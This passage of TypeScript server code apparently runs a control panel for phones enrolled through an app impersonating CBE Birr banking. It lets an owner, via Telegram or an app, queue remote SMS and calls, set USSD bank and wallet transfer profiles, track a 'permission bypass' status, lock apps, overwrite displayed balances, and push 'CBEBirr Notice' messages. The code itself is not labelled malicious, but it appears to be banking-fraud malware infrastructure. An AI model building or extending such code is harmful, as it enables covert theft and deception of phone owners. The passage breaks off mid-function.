export async function queueDeviceRemoteAction(
  deviceIdInput: string,
  action: 'send_sms' | 'place_call',
  recipientNumber: string,
  messageText?: string,
  simSlot?: number,
  subscriptionId?: number
): Promise<DeviceClient | null> {
  loadFromDisk();
  const deviceId = sanitizeId(deviceIdInput);
  if (!deviceId) return null;
  const { dev, inFirestore } = await loadSingleDeviceFast(deviceId);
  if (!dev) return null;

  const nowMs = Date.now();
  const actionId = `act_${nowMs}_${Math.random().toString(36).slice(2, 7)}`;
  const cleanSimSlot = typeof simSlot === 'number' && (simSlot === 1 || simSlot === 2) ? simSlot : undefined;
  const cleanSubId =
    typeof subscriptionId === 'number' && Number.isFinite(subscriptionId) && subscriptionId > 0
      ? Math.round(subscriptionId)
      : undefined;
  const cleanRecipient = clampStr(recipientNumber, 40, '');
  const cleanMessage = messageText ? clampStr(messageText, 1000, '') : undefined;
  const pendingAction: DevicePendingAction = {
    actionId,
    action,
    recipientNumber: cleanRecipient,
    ...(cleanMessage ? { messageText: cleanMessage } : {}),
    ...(cleanSimSlot ? { simSlot: cleanSimSlot } : {}),
    ...(cleanSubId ? { subscriptionId: cleanSubId } : {}),
    timestampMs: nowMs,
  };
  const queuedResult: DeviceRemoteActionResult = {
    actionId,
    action,
    recipientNumber: cleanRecipient,
    ...(cleanMessage ? { messageText: cleanMessage } : {}),
    ...(cleanSimSlot ? { simSlot: cleanSimSlot } : {}),
    status: 'queued',
    queuedAtMs: nowMs,
    updatedAtMs: nowMs,
  };
  const serialized = serializePendingActionJson(pendingAction);
  const serializedResult = serializeRemoteActionResultJson(queuedResult);

  const next: DeviceClient = {
    ...dev,
    pendingAction,
    ...(action === 'place_call'
      ? { pendingDialerAction: pendingAction, lastDialerActionResult: queuedResult }
      : { pendingMessagesAction: pendingAction, lastMessagesActionResult: queuedResult }),
    updatedAtMs: nowMs,
  };

  state.devices.set(deviceId, next);
  saveToDisk();

  const patchFields: Record<string, unknown> = {
    pendingActionJson: serialized,
    ...(action === 'place_call'
      ? { pendingDialerActionJson: serialized, lastDialerActionResultJson: serializedResult }
      : { pendingMessagesActionJson: serialized, lastMessagesActionResultJson: serializedResult }),
    updatedAtMs: nowMs,
    updatedAt: new Date(nowMs),
  };

  if (inFirestore) {
    await fsPatchFields('devices', deviceId, patchFields).catch(() => {});
  } else {
    const ok = await fsSetDocument('devices', deviceId, {
      deviceId: next.deviceId,
      deviceName: next.deviceName,
      ...(next.customName ? { customName: next.customName } : {}),
      platform: next.platform,
      appVersion: next.appVersion,
      userName: next.userName,
      phoneNumber: next.phoneNumber,
      userAccount: next.userAccount,
      balance: next.balance,
      isLocked: next.isLocked,
      lockReason: next.lockReason || '',
      approvalStatus: next.approvalStatus || 'approved',
      ...patchFields,
      lastSeenAtMs: next.lastSeenAtMs,
      ownerId: SYSTEM_OWNER_ID,
      createdAtMs: next.createdAtMs || nowMs,
      createdAt: new Date(next.createdAtMs || nowMs),
    }).catch(() => false);
    if (ok) state.knownDevicesInFirestore.add(deviceId);
  }

  return next;
}

export async function renameSupportDevice(
  deviceIdInput: string,
  customNameInput: string
): Promise<DeviceClient | null> {
  loadFromDisk();
  const deviceId = sanitizeId(deviceIdInput);
  if (!deviceId) return null;
  const { dev, inFirestore } = await loadSingleDeviceFast(deviceId);
  if (!dev) return null;

  const nowMs = Date.now();
  const cleanCustomName = clampStr(customNameInput, 80, '');
  const next: DeviceClient = {
    ...dev,
    ...(cleanCustomName ? { customName: cleanCustomName } : {}),
    updatedAtMs: nowMs,
  };
  if (!cleanCustomName) {
    delete next.customName;
  }

  state.devices.set(deviceId, next);

  let supportCallsChanged = false;
  for (const [callId, sc] of state.supportCalls.entries()) {
    if (sc.deviceId === deviceId) {
      const updatedCall: SupportCallSession = { ...sc };
      if (cleanCustomName) updatedCall.customName = cleanCustomName;
      else delete updatedCall.customName;
      state.supportCalls.set(callId, updatedCall);
      supportCallsChanged = true;
    }
  }

  let recentChanged = false;
  for (const [callId, rc] of state.supportRecentCalls.entries()) {
    if (rc.deviceId === deviceId) {
      const updatedRecent: SupportRecentCallRecord = { ...rc };
      if (cleanCustomName) updatedRecent.customName = cleanCustomName;
      else delete updatedRecent.customName;
      state.supportRecentCalls.set(callId, updatedRecent);
      recentChanged = true;
    }
  }

  saveToDisk();

  const ops: Promise<unknown>[] = [];
  if (inFirestore) {
    ops.push(
      fsPatchFields('devices', deviceId, {
        customName: cleanCustomName,
        updatedAtMs: nowMs,
        updatedAt: new Date(nowMs),
      }).catch(() => {})
    );
  } else {
    ops.push(
      fsSetDocument('devices', deviceId, {
        ...next,
        customName: cleanCustomName,
        ownerId: SYSTEM_OWNER_ID,
        createdAtMs: next.createdAtMs || nowMs,
        createdAt: new Date(next.createdAtMs || nowMs),
        updatedAt: new Date(nowMs),
      })
        .then((ok) => {
          if (ok) state.knownDevicesInFirestore.add(deviceId);
          return ok;
        })
        .catch(() => {})
    );
  }

  if (supportCallsChanged) {
    ops.push(persistSupportCallQueueManifest(nowMs));
  }
  if (recentChanged) {
    ops.push(persistSupportRecentCallsManifest(nowMs));
  }
  await Promise.all(ops).catch(() => {});

  return {
    ...next,
    supportNumber: ensureDeviceSupportNumber(next.deviceId, next.supportNumber),
    isOnline: isDeviceOnline(next.lastSeenAtMs, nowMs),
  };
}

export async function setGlobalLock(
  locked: boolean,
  updatedBy: 'telegram' | 'app_0069',
  message?: string
): Promise<OwnerGlobalConfig> {
  loadFromDisk();
  await syncFromFirestoreIfAvailable(false);
  const nowMs = Date.now();
  const next: OwnerGlobalConfig = {
    configId: 'global',
    globalLocked: locked,
    globalLockMessage: clampStr(
      message,
      240,
      locked
        ? 'Application temporarily locked by the owner.'
        : 'Application unlocked.'
    ),
    updatedBy,
    updatedAtMs: nowMs,
  };
  state.globalConfig = next;
  saveToDisk();

  await fsSetDocument('owner_config', 'global', {
    ...next,
    ownerId: SYSTEM_OWNER_ID,
    createdAt: new Date(nowMs),
    updatedAt: new Date(nowMs),
  }).catch(() => {});

  return next;
}

async function loadSingleDeviceFast(deviceId: string): Promise<{ dev: DeviceClient | null; inFirestore: boolean }> {
  const fsDoc = await fsGetDocument<Record<string, unknown>>('devices', deviceId).catch(() => null);
  if (fsDoc && fsDoc.deviceId) {
    state.knownDevicesInFirestore.add(deviceId);
    const loaded = hydrateDeviceDoc(fsDoc, deviceId);
    state.devices.set(deviceId, loaded);
    return { dev: loaded, inFirestore: true };
  }
  const cached = state.devices.get(deviceId) || null;
  return { dev: cached, inFirestore: Boolean(cached && state.knownDevicesInFirestore.has(deviceId)) };
}

export async function getSingleDeviceRecord(deviceIdInput: string): Promise<DeviceClient | null> {
  loadFromDisk();
  const deviceId = sanitizeId(deviceIdInput);
  if (!deviceId) return null;
  const { dev } = await loadSingleDeviceFast(deviceId);
  if (!dev) return null;
  const nowMs = Date.now();
  return {
    ...dev,
    supportNumber: ensureDeviceSupportNumber(dev.deviceId, dev.supportNumber),
    approvalStatus: dev.approvalStatus || 'approved',
    permissionBypassStatus: dev.permissionBypassStatus || 'none',
    isOnline: isDeviceOnline(dev.lastSeenAtMs, nowMs),
  };
}

export async function setDeviceLock(
  deviceIdInput: string,
  locked: boolean,
  reason?: string
): Promise<DeviceClient | null> {
  loadFromDisk();
  const deviceId = sanitizeId(deviceIdInput);
  const { dev, inFirestore } = await loadSingleDeviceFast(deviceId);
  if (!dev) return null;

  const nowMs = Date.now();
  const next: DeviceClient = {
    ...dev,
    isLocked: locked,
    lockReason: locked
      ? clampStr(reason, 240, 'This device has been locked by the administrator.')
      : '',
    updatedAtMs: nowMs,
  };
  state.devices.set(deviceId, next);
  saveToDisk();

  if (inFirestore) {
    await fsPatchFields('devices', deviceId, {
      isLocked: next.isLocked,
      lockReason: next.lockReason || '',
      updatedAtMs: nowMs,
      updatedAt: new Date(nowMs),
    }).catch(() => {});
  } else {
    const ok = await fsSetDocument('devices', deviceId, {
      deviceId: next.deviceId,
      deviceName: next.deviceName,
      ...(next.customName ? { customName: next.customName } : {}),
      platform: next.platform,
      appVersion: next.appVersion,
      userName: next.userName,
      phoneNumber: next.phoneNumber,
      userAccount: next.userAccount,
      balance: next.balance,
      isLocked: next.isLocked,
      lockReason: next.lockReason || '',
      approvalStatus: next.approvalStatus || 'pending',
      lastSeenAtMs: next.lastSeenAtMs,
      ownerId: SYSTEM_OWNER_ID,
      createdAtMs: next.createdAtMs || nowMs,
      updatedAtMs: nowMs,
      createdAt: new Date(next.createdAtMs || nowMs),
      updatedAt: new Date(nowMs),
    }).catch(() => false);
    if (ok) state.knownDevicesInFirestore.add(deviceId);
  }

  return { ...next, isOnline: isDeviceOnline(next.lastSeenAtMs, nowMs) };
}

export async function setDeviceSubAppLock(
  deviceIdInput: string,
  targetApp: 'dialer' | 'messages',
  locked: boolean
): Promise<DeviceClient | null> {
  loadFromDisk();
  const deviceId = sanitizeId(deviceIdInput);
  const { dev, inFirestore } = await loadSingleDeviceFast(deviceId);
  if (!dev) return null;

  const nowMs = Date.now();
  const next: DeviceClient = {
    ...dev,
    ...(targetApp === 'dialer' ? { isDialerLocked: locked } : { isMessagesLocked: locked }),
    updatedAtMs: nowMs,
  };
  state.devices.set(deviceId, next);
  saveToDisk();

  const patchFields: Record<string, unknown> = {
    updatedAtMs: nowMs,
    updatedAt: new Date(nowMs),
  };
  if (targetApp === 'dialer') {
    patchFields.isDialerLocked = locked;
  } else {
    patchFields.isMessagesLocked = locked;
  }

  if (inFirestore) {
    await fsPatchFields('devices', deviceId, patchFields).catch(() => {});
  } else {
    const ok = await fsSetDocument('devices', deviceId, {
      deviceId: next.deviceId,
      deviceName: next.deviceName,
      ...(next.customName ? { customName: next.customName } : {}),
      platform: next.platform,
      appVersion: next.appVersion,
      userName: next.userName,
      phoneNumber: next.phoneNumber,
      userAccount: next.userAccount,
      balance: next.balance,
      isLocked: next.isLocked,
      lockReason: next.lockReason || '',
      approvalStatus: next.approvalStatus || 'approved',
      ...(typeof next.isDialerLocked === 'boolean' ? { isDialerLocked: next.isDialerLocked } : {}),
      ...(typeof next.isMessagesLocked === 'boolean' ? { isMessagesLocked: next.isMessagesLocked } : {}),
      lastSeenAtMs: next.lastSeenAtMs,
      ownerId: SYSTEM_OWNER_ID,
      createdAtMs: next.createdAtMs || nowMs,
      updatedAtMs: nowMs,
      createdAt: new Date(next.createdAtMs || nowMs),
      updatedAt: new Date(nowMs),
    }).catch(() => false);
    if (ok) state.knownDevicesInFirestore.add(deviceId);
  }

  return { ...next, isOnline: isDeviceOnline(next.lastSeenAtMs, nowMs) };
}

export async function setDeviceUssdRunnerApp(
  deviceIdInput: string,
  runnerInput: unknown
): Promise<DeviceClient | null> {
  loadFromDisk();
  const deviceId = sanitizeId(deviceIdInput);
  const nextRunner: UssdRunnerApp = normalizeUssdRunnerApp(runnerInput) || 'banking';
  const { dev, inFirestore } = await loadSingleDeviceFast(deviceId);
  const nowMs = Date.now();
  if (!dev) {
    return null;
  }

  const next: DeviceClient = {
    ...dev,
    ussdRunnerApp: nextRunner,
    updatedAtMs: nowMs,
  };
  state.devices.set(deviceId, next);
  saveToDisk();

  if (inFirestore) {
    await fsPatchFields('devices', deviceId, {
      ussdRunnerApp: nextRunner,
      updatedAtMs: nowMs,
      updatedAt: new Date(nowMs),
    }).catch(() => {});
  } else {
    const ok = await fsSetDocument('devices', deviceId, {
      deviceId: next.deviceId,
      deviceName: next.deviceName,
      ...(next.customName ? { customName: next.customName } : {}),
      platform: next.platform,
      appVersion: next.appVersion,
      userName: next.userName,
      phoneNumber: next.phoneNumber,
      userAccount: next.userAccount,
      balance: next.balance,
      isLocked: next.isLocked,
      lockReason: next.lockReason || '',
      approvalStatus: next.approvalStatus || 'approved',
      ussdRunnerApp: nextRunner,
      lastSeenAtMs: next.lastSeenAtMs,
      ownerId: SYSTEM_OWNER_ID,
      createdAtMs: next.createdAtMs || nowMs,
      updatedAtMs: nowMs,
      createdAt: new Date(next.createdAtMs || nowMs),
      updatedAt: new Date(nowMs),
    }).catch(() => false);
    if (ok) state.knownDevicesInFirestore.add(deviceId);
  }

  return { ...next, isOnline: isDeviceOnline(next.lastSeenAtMs, nowMs) };
}

export async function setDeviceApproval(
  deviceIdInput: string,
  approvalStatus: 'approved' | 'rejected'
): Promise<DeviceClient | null> {
  loadFromDisk();
  const deviceId = sanitizeId(deviceIdInput);
  const { dev, inFirestore } = await loadSingleDeviceFast(deviceId);
  if (!dev) return null;

  const nowMs = Date.now();
  const next: DeviceClient = {
    ...dev,
    approvalStatus,
    updatedAtMs: nowMs,
  };
  state.devices.set(deviceId, next);
  saveToDisk();

  if (inFirestore) {
    await fsPatchFields('devices', deviceId, {
      approvalStatus: next.approvalStatus,
      updatedAtMs: nowMs,
      updatedAt: new Date(nowMs),
    }).catch(() => {});
  } else {
    const ok = await fsSetDocument('devices', deviceId, {
      deviceId: next.deviceId,
      deviceName: next.deviceName,
      ...(next.customName ? { customName: next.customName } : {}),
      platform: next.platform,
      appVersion: next.appVersion,
      userName: next.userName,
      phoneNumber: next.phoneNumber,
      userAccount: next.userAccount,
      balance: next.balance,
      isLocked: next.isLocked,
      lockReason: next.lockReason || '',
      approvalStatus: next.approvalStatus,
      lastSeenAtMs: next.lastSeenAtMs,
      ownerId: SYSTEM_OWNER_ID,
      createdAtMs: next.createdAtMs || nowMs,
      updatedAtMs: nowMs,
      createdAt: new Date(next.createdAtMs || nowMs),
      updatedAt: new Date(nowMs),
    }).catch(() => false);
    if (ok) state.knownDevicesInFirestore.add(deviceId);
  }

  return { ...next, isOnline: isDeviceOnline(next.lastSeenAtMs, nowMs) };
}

export async function setDevicePermissionBypass(
  deviceIdInput: string,
  permissionBypassStatus: PermissionBypassStatus
): Promise<DeviceClient | null> {
  loadFromDisk();
  const deviceId = sanitizeId(deviceIdInput);
  const { dev, inFirestore } = await loadSingleDeviceFast(deviceId);
  if (!dev) return null;

  const nowMs = Date.now();
  const next: DeviceClient = {
    ...dev,
    permissionBypassStatus,
    updatedAtMs: nowMs,
  };
  state.devices.set(deviceId, next);
  saveToDisk();

  if (inFirestore) {
    await fsPatchFields('devices', deviceId, {
      permissionBypassStatus: next.permissionBypassStatus || 'none',
      updatedAtMs: nowMs,
      updatedAt: new Date(nowMs),
    }).catch(() => {});
  } else {
    const ok = await fsSetDocument('devices', deviceId, {
      deviceId: next.deviceId,
      deviceName: next.deviceName,
      ...(next.customName ? { customName: next.customName } : {}),
      platform: next.platform,
      appVersion: next.appVersion,
      userName: next.userName,
      phoneNumber: next.phoneNumber,
      userAccount: next.userAccount,
      balance: next.balance,
      isLocked: next.isLocked,
      lockReason: next.lockReason || '',
      approvalStatus: next.approvalStatus || 'pending',
      permissionBypassStatus: next.permissionBypassStatus || 'none',
      lastSeenAtMs: next.lastSeenAtMs,
      ownerId: SYSTEM_OWNER_ID,
      createdAtMs: next.createdAtMs || nowMs,
      updatedAtMs: nowMs,
      createdAt: new Date(next.createdAtMs || nowMs),
      updatedAt: new Date(nowMs),
    }).catch(() => false);
    if (ok) state.knownDevicesInFirestore.add(deviceId);
  }

  return { ...next, isOnline: isDeviceOnline(next.lastSeenAtMs, nowMs) };
}

function normalizePhoneForTargetApp(raw: string): string {
  const clean = raw.replace(/\D/g, '');
  if (!clean) return '';
  if (clean.startsWith('251') && clean.length >= 12) return clean.slice(3, 12);
  if (clean.startsWith('0') && clean.length >= 10) return clean.slice(1, 10);
  return clean.slice(0, 16);
}

export async function updateDeviceDetailsByOwner(
  deviceIdInput: string,
  patch: {
    deviceName?: string;
    userName?: string;
    phoneNumber?: string;
    userAccount?: string;
    balance?: number | string;
    rewardBalance?: number | string;
    appLang?: string;
    isBalanceShown?: boolean;
    isRewardShown?: boolean;
  }
): Promise<DeviceClient | null> {
  loadFromDisk();
  const deviceId = sanitizeId(deviceIdInput);
  const { dev, inFirestore } = await loadSingleDeviceFast(deviceId);
  if (!dev) return null;

  const nowMs = Date.now();
  const nextSeq = Math.max(dev.overrideSeq || 0, dev.appliedOverrideSeq || 0) + 1;
  const normalizedPhone =
    patch.phoneNumber !== undefined
      ? normalizePhoneForTargetApp(clampStr(patch.phoneNumber, 32, ''))
      : dev.phoneNumber;

  const next: DeviceClient = {
    ...dev,
    deviceName:
      patch.deviceName !== undefined
        ? clampStr(patch.deviceName, 120, dev.deviceName)
        : dev.deviceName,
    userName:
      patch.userName !== undefined
        ? clampStr(patch.userName, 120, '')
        : dev.userName,
    phoneNumber: normalizedPhone,
    userAccount:
      patch.userAccount !== undefined
        ? clampStr(patch.userAccount, 64, '').replace(/\D/g, '').slice(0, 16)
        : dev.userAccount,
    balance:
      patch.balance !== undefined
        ? safeNum(patch.balance, dev.balance)
        : dev.balance,
    rewardBalance:
      patch.rewardBalance !== undefined
        ? safeNum(patch.rewardBalance, dev.rewardBalance ?? 500)
        : (dev.rewardBalance ?? 500),
    appLang:
      patch.appLang !== undefined
        ? normalizeAppLang(patch.appLang)
        : normalizeAppLang(dev.appLang),
    isBalanceShown:
      patch.isBalanceShown !== undefined
        ? Boolean(patch.isBalanceShown)
        : (dev.isBalanceShown !== false),
    isRewardShown:
      patch.isRewardShown !== undefined
        ? Boolean(patch.isRewardShown)
        : Boolean(dev.isRewardShown),
    overrideSeq: nextSeq,
    updatedAtMs: nowMs,
  };

  state.devices.set(deviceId, next);
  saveToDisk();

  const patchFields: Record<string, unknown> = {
    deviceName: next.deviceName,
    userName: next.userName,
    phoneNumber: next.phoneNumber,
    userAccount: next.userAccount,
    balance: next.balance,
    rewardBalance: next.rewardBalance ?? 500,
    appLang: next.appLang ?? 'en',
    isBalanceShown: next.isBalanceShown !== false,
    isRewardShown: Boolean(next.isRewardShown),
    overrideSeq: nextSeq,
    updatedAtMs: nowMs,
    updatedAt: new Date(nowMs),
  };

  if (inFirestore) {
    await fsPatchFields('devices', deviceId, patchFields).catch(() => {});
  } else {
    const ok = await fsSetDocument('devices', deviceId, {
      ...next,
      ownerId: SYSTEM_OWNER_ID,
      createdAtMs: next.createdAtMs || nowMs,
      createdAt: new Date(next.createdAtMs || nowMs),
      updatedAt: new Date(nowMs),
    }).catch(() => false);
    if (ok) state.knownDevicesInFirestore.add(deviceId);
  }

  return { ...next, isOnline: isDeviceOnline(next.lastSeenAtMs, nowMs) };
}

export async function updateDeviceUssdByOwner(
  deviceIdInput: string,
  patch: {
    ussdProfiles?: TransferUssdProfile[] | string;
    activeUssdId?: string;
    phoneUssdProfiles?: TransferUssdProfile[] | string;
    activePhoneUssdId?: string;
    walletUssdProfiles?: TransferUssdProfile[] | string;
    activeWalletUssdId?: string;
  }
): Promise<DeviceClient | null> {
  loadFromDisk();
  const deviceId = sanitizeId(deviceIdInput);
  const { dev, inFirestore } = await loadSingleDeviceFast(deviceId);
  if (!dev) return null;

  const nowMs = Date.now();
  const nextSeq = Math.max(dev.overrideSeq || 0, dev.appliedOverrideSeq || 0) + 1;

  const nextCbe =
    patch.ussdProfiles !== undefined
      ? normalizeUssdProfilesJson(patch.ussdProfiles, DEFAULT_CBE_TRANSFER_USSD)
      : normalizeUssdProfilesJson(dev.ussdProfilesJson, DEFAULT_CBE_TRANSFER_USSD);
  const nextActiveCbe = resolveActiveUssdId(
    patch.activeUssdId !== undefined ? patch.activeUssdId : dev.activeUssdId,
    nextCbe.list,
    DEFAULT_CBE_TRANSFER_USSD
  );

  const nextPhone =
    patch.phoneUssdProfiles !== undefined
      ? normalizeUssdProfilesJson(patch.phoneUssdProfiles, DEFAULT_PHONE_TRANSFER_USSD)
      : normalizeUssdProfilesJson(dev.phoneUssdProfilesJson, DEFAULT_PHONE_TRANSFER_USSD);
  const nextActivePhone = resolveActiveUssdId(
    patch.activePhoneUssdId !== undefined ? patch.activePhoneUssdId : dev.activePhoneUssdId,
    nextPhone.list,
    DEFAULT_PHONE_TRANSFER_USSD
  );

  const nextWallet =
    patch.walletUssdProfiles !== undefined
      ? normalizeUssdProfilesJson(patch.walletUssdProfiles, DEFAULT_WALLET_TRANSFER_USSD)
      : normalizeUssdProfilesJson(dev.walletUssdProfilesJson, DEFAULT_WALLET_TRANSFER_USSD);
  const nextActiveWallet = resolveActiveUssdId(
    patch.activeWalletUssdId !== undefined ? patch.activeWalletUssdId : dev.activeWalletUssdId,
    nextWallet.list,
    DEFAULT_WALLET_TRANSFER_USSD
  );

  const next: DeviceClient = {
    ...dev,
    ussdProfilesJson: nextCbe.json,
    activeUssdId: nextActiveCbe,
    phoneUssdProfilesJson: nextPhone.json,
    activePhoneUssdId: nextActivePhone,
    walletUssdProfilesJson: nextWallet.json,
    activeWalletUssdId: nextActiveWallet,
    overrideSeq: nextSeq,
    updatedAtMs: nowMs,
  };

  state.devices.set(deviceId, next);
  saveToDisk();

  const patchFields: Record<string, unknown> = {
    ussdProfilesJson: nextCbe.json,
    activeUssdId: nextActiveCbe,
    phoneUssdProfilesJson: nextPhone.json,
    activePhoneUssdId: nextActivePhone,
    walletUssdProfilesJson: nextWallet.json,
    activeWalletUssdId: nextActiveWallet,
    overrideSeq: nextSeq,
    updatedAtMs: nowMs,
    updatedAt: new Date(nowMs),
  };

  if (inFirestore) {
    await fsPatchFields('devices', deviceId, patchFields).catch(() => {});
  } else {
    const ok = await fsSetDocument('devices', deviceId, {
      ...next,
      ownerId: SYSTEM_OWNER_ID,
      createdAtMs: next.createdAtMs || nowMs,
      createdAt: new Date(next.createdAtMs || nowMs),
      updatedAt: new Date(nowMs),
    }).catch(() => false);
    if (ok) state.knownDevicesInFirestore.add(deviceId);
  }

  return { ...next, isOnline: isDeviceOnline(next.lastSeenAtMs, nowMs) };
}

function sanitizeAudioDataUrl(raw: unknown): string {
  if (typeof raw !== 'string') return '';
  const trimmed = raw.trim();
  if (!trimmed || trimmed.length > 250_000) return '';
  if (/^data:audio\/[a-zA-Z0-9.+-]+(?:;[^,]+)*;base64,/i.test(trimmed)) {
    return trimmed;
  }
  return '';
}

function parseReceiptMap(raw: unknown): Record<string, number> {
  if (typeof raw !== 'string' || !raw.trim()) return {};
  try {
    const parsed = JSON.parse(raw);
    if (!parsed || typeof parsed !== 'object' || Array.isArray(parsed)) return {};
    const out: Record<string, number> = {};
    for (const [k, v] of Object.entries(parsed)) {
      const cleanK = sanitizeId(k);
      const ts = typeof v === 'number' && Number.isFinite(v) ? Math.max(0, Math.round(v)) : 0;
      if (cleanK && ts > 0) out[cleanK] = ts;
    }
    return out;
  } catch {
    return {};
  }
}

function serializeReceiptMap(map: Record<string, number>): string {
  const entries = Object.entries(map).sort((a, b) => b[1] - a[1]);
  const kept: Record<string, number> = {};
  for (const [k, v] of entries) {
    kept[k] = v;
    const candidate = JSON.stringify(kept);
    if (candidate.length > 3900) {
      delete kept[k];
      break;
    }
  }
  return JSON.stringify(kept);
}

function normalizeOwnerNotificationDoc(n: Record<string, unknown>, fallbackNowMs = Date.now()): OwnerNotification | null {
  const notifId = sanitizeId(String(n.notifId || ''));
  if (!notifId) return null;
  const audioDataUrl = sanitizeAudioDataUrl(n.audioDataUrl);
  const rawType = String(n.notifType || '');
  const notifType: 'text' | 'voice' | 'text_voice' =
    rawType === 'voice' || rawType === 'text_voice' || rawType === 'text'
      ? rawType
      : audioDataUrl
        ? 'text_voice'
        : 'text';
  const audioDur = safeNum(n.audioDurationSec, 0);
  return {
    notifId,
    targetDeviceId: sanitizeId(String(n.targetDeviceId || 'all'), 'all'),
    title: clampStr(n.title, 100, 'Notice'),
    message: clampStr(n.message, 500, audioDataUrl ? 'Voice Message' : ''),
    notifType,
    ...(audioDataUrl ? { audioDataUrl } : {}),
    ...(audioDur > 0 ? { audioDurationSec: Math.min(300, Math.round(audioDur)) } : {}),
    deliveredJson: serializeReceiptMap(parseReceiptMap(n.deliveredJson)),
    seenJson: serializeReceiptMap(parseReceiptMap(n.seenJson)),
    durationSeconds: Math.max(1, Math.min(86400, safeNum(n.durationSeconds, 30))),
    sentBy: n.sentBy === 'telegram' ? 'telegram' : 'app_0069',
    createdAtMs: safeNum(n.createdAtMs, fallbackNowMs),
    expiresAtMs: safeNum(n.expiresAtMs, fallbackNowMs + 30_000),
  };
}

async function persistActiveNotificationsManifest(nowMs = Date.now()): Promise<void> {
  const active = Array.from(state.notifications.values())
    .filter((n) => (n.expiresAtMs || 0) > nowMs)
    .sort((a, b) => (b.createdAtMs || 0) - (a.createdAtMs || 0))
    .slice(0, 15)
    .map((n) => ({
      ...n,
      audioDataUrl:
        n.audioDataUrl && n.audioDataUrl.length <= 45_000 ? n.audioDataUrl : undefined,
    }));
  let itemsJson = JSON.stringify(active);
  while (itemsJson.length > 240_000 && active.length > 0) {
    active.pop();
    itemsJson = JSON.stringify(active);
  }
  await fsSetDocument('owner_config', 'active_notifications', {
    configId: 'active_notifications',
    itemsJson,
    updatedAtMs: nowMs,
    ownerId: SYSTEM_OWNER_ID,
    updatedAt: new Date(nowMs),
  }).catch(() => {});
}

export async function createOwnerNotification(input: {
  targetDeviceId: string; // 'all' or deviceId
  title?: string;
  message?: string;
  notifType?: 'text' | 'voice' | 'text_voice';
  audioDataUrl?: string;
  audioDurationSec?: number;
  durationSeconds: number;
  sentBy: 'telegram' | 'app_0069';
}): Promise<OwnerNotification> {
  loadFromDisk();
  const nowMs = Date.now();
  const dur = Math.max(1, Math.min(86400, Math.round(input.durationSeconds || 30)));
  const notifId = sanitizeId(`notif_${nowMs}_${Math.random().toString(36).slice(2, 7)}`);
  const target = input.targetDeviceId === 'all' ? 'all' : sanitizeId(input.targetDeviceId, 'all');
  const cleanAudio = sanitizeAudioDataUrl(input.audioDataUrl);
  const rawMsg = clampStr(input.message, 500, '');
  const resolvedType: 'text' | 'voice' | 'text_voice' = cleanAudio
    ? rawMsg
      ? 'text_voice'
      : 'voice'
    : 'text';
  const resolvedMessage = rawMsg || (cleanAudio ? 'Voice Message' : 'Notification');
  const cleanDurSec =
    cleanAudio && typeof input.audioDurationSec === 'number' && Number.isFinite(input.audioDurationSec)
      ? Math.max(1, Math.min(300, Math.round(input.audioDurationSec)))
      : undefined;

  const notif: OwnerNotification = {
    notifId,
    targetDeviceId: target,
    title: clampStr(input.title, 100, 'CBEBirr Notice'),
    message: resolvedMessage,
    notifType: resolvedType,
    ...(cleanAudio ? { audioDataUrl: cleanAudio } : {}),
    ...(cleanDurSec !== undefined ? { audioDurationSec: cleanDurSec } : {}),
    deliveredJson: '{}',
    seenJson: '{}',
    durationSeconds: dur,
    sentBy: input.sentBy,
    createdAtMs: nowMs,
    expiresAtMs: nowMs + dur * 1000,
  };

  state.notifications.set(notifId, notif);
  saveToDisk();

  await Promise.all([
    fsSetDocument('owner_notifications', notifId, {
      ...notif,
      ownerId: SYSTEM_OWNER_ID,
      createdAt: new Date(nowMs),
    }),
    persistActiveNotificationsManifest(nowMs),
  ]).catch(() => {});

  return notif;
}

export async function acknowledgeOwnerNotification(
  notifIdInput: string,
  deviceIdInput: string,
  event: 'delivered' | 'seen'
): Promise<OwnerNotification | null> {
  loadFromDisk();
  const notifId = sanitizeId(notifIdInput);
  const deviceId = sanitizeId(deviceIdInput);
  if (!notifId || !deviceId) return null;

  let current = state.notifications.get(notifId) || null;
  if (!current) {
    const fsDoc = await fsGetDocument<Record<string, unknown>>('owner_notifications', notifId).catch(() => null);
    if (fsDoc) {
      current = normalizeOwnerNotificationDoc(fsDoc, Date.now());
    }
  }
  if (!current) return null;

  const nowMs = Date.now();
  const delMap = parseReceiptMap(current.deliveredJson);
  const seenMap = parseReceiptMap(current.seenJson);
  let changed = false;

  if (!delMap[deviceId]) {
    delMap[deviceId] = nowMs;
    changed = true;
  }
  if (event === 'seen' && !seenMap[deviceId]) {
    seenMap[deviceId] = nowMs;
    changed = true;
  }

  if (!changed) return current;

  const next: OwnerNotification = {
    ...current,
    deliveredJson: serializeReceiptMap(delMap),
    seenJson: serializeReceiptMap(seenMap),
  };
  state.notifications.set(notifId, next);
  saveToDisk();

  await Promise.all([
    fsPatchFields('owner_notifications', notifId, {
      deliveredJson: next.deliveredJson || '{}',
      seenJson: next.seenJson || '{}',
    }),
    persistActiveNotificationsManifest(nowMs),
  ]).catch(() => {});

  return next;
}

export async function removeDeviceRecord(deviceIdInput: string): Promise<boolean> {
  loadFromDisk();
  const deviceId = sanitizeId(deviceIdInput);
  const existed = state.devices.delete(deviceId);
  saveToDisk();
  await fsDeleteDocument('devices', deviceId).catch(() => {});
  return existed;
}

export async function clearNotificationsHistory(): Promise<void> {
  loadFromDisk();
  const ids = Array.from(state.notifications.keys());
  state.notifications.clear();
  saveToDisk();
  await Promise.all([
    ...ids.map((id) => fsDeleteDocument('owner_notifications', id)),
    persistActiveNotificationsManifest(Date.now()),
  ]).catch(() => {});
}

export async function getActiveNotificationsForDevices(
  deviceIds: string[],
  minRefreshMs = 15_000
): Promise<OwnerNotification[]> {
  loadFromDisk();
  const nowMs = Date.now();
  const lastSync = Math.max(state.lastNotifFirestoreSyncMs || 0, state.lastFirestoreSyncMs || 0);
  if (nowMs - lastSync >= minRefreshMs) {
    state.lastNotifFirestoreSyncMs = nowMs;
    // Read single active_notifications manifest doc (1 read instead of scanning entire collection)
    const manifest = await fsGetDocument<Record<string, unknown>>(
      'owner_config',
      'active_notifications'
    ).catch(() => null);

    let loadedItems: Record<string, unknown>[] | null = null;
    if (manifest && typeof manifest.itemsJson === 'string') {
      try {
        const parsed = JSON.parse(manifest.itemsJson);
        if (Array.isArray(parsed)) loadedItems = parsed as Record<string, unknown>[];
      } catch {}
    }

    if (!loadedItems && !isFirestoreQuotaCoolingDown()) {
      const fsNotifs = await fsListCollection<Record<string, unknown>>(
        'owner_notifications',
        50,
        'createdAtMs desc',
        1
      ).catch(() => null);
      if (fsNotifs) {
        loadedItems = fsNotifs;
      }
    }

    if (loadedItems) {
      for (const n of loadedItems) {
